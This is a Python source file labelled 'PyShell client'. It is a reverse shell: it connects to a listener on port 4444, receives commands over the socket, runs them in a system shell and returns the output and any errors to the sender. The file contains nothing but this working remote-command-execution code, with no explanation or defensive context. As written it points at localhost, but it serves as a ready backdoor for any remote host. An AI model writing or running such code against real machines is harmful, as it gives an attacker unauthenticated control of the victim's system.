#PyShell client
import socket
import shlex
import subprocess

client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
client.connect(("127.0.0.1", 4444))

while True:
    data = client.recv(1024)
    command = data.decode('utf-8')
    cmd = shlex.split(command)
    print(cmd)
    try:
        output = subprocess.check_output(cmd, stderr=subprocess.STDOUT, shell=True, text=True)
        client.send(output.encode())
    except Exception as e:
        print(f'[*] Error {e}')
        error_msg = str(e)
        client.send(error_msg.encode())